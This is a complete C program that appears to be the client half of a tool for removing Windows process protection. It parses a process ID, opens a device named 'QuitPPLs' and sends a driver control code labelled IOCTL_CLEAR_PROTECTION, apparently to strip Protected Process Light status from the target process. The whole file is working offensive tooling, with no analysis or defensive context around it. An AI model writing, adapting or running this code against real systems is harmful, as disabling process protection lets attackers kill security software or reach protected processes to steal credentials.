#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <errno.h>

#define IOCTL_CLEAR_PROTECTION \
    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x800, METHOD_BUFFERED, FILE_WRITE_DATA)

int main(int argc, char *argv[]) {
    if (argc != 2) {
        fprintf(stderr, "Usage: %s <PID>\n", argv[0]);
        return 1;
    }

    if (argv[1][0] == '\0' || argv[1][0] == '-') {
        fprintf(stderr, "Invalid PID: %s\n", argv[1]);
        return 1;
    }

    errno = 0;
    char *endPtr = NULL;
    unsigned long parsedPid = strtoul(argv[1], &endPtr, 10);
    if (errno == ERANGE || *endPtr != '\0' || parsedPid == 0 || parsedPid > ULONG_MAX) {
        fprintf(stderr, "Invalid PID: %s\n", argv[1]);
        return 1;
    }

    DWORD pid = (DWORD)parsedPid;

    HANDLE hDevice = CreateFileA(
        "\\\\.\\QuitPPLs",
        GENERIC_READ | GENERIC_WRITE,
        0,
        NULL,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL,
        NULL
    );

    if (hDevice == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "CreateFile failed. Error code: %lu\n", GetLastError());
        return 1;
    }

    DWORD bytesReturned = 0;
    BOOL ok = DeviceIoControl(
        hDevice,
        IOCTL_CLEAR_PROTECTION,
        &pid,
        sizeof(pid),
        NULL,
        0,
        &bytesReturned,
        NULL
    );

    if (!ok) {
        fprintf(stderr, "DeviceIoControl failed. Error code: %lu\n", GetLastError());
        CloseHandle(hDevice);
        return 1;
    }

    printf("Sent IOCTL_CLEAR_PROTECTION for PID %lu\n", pid);
    CloseHandle(hDevice);
    return 0;
}
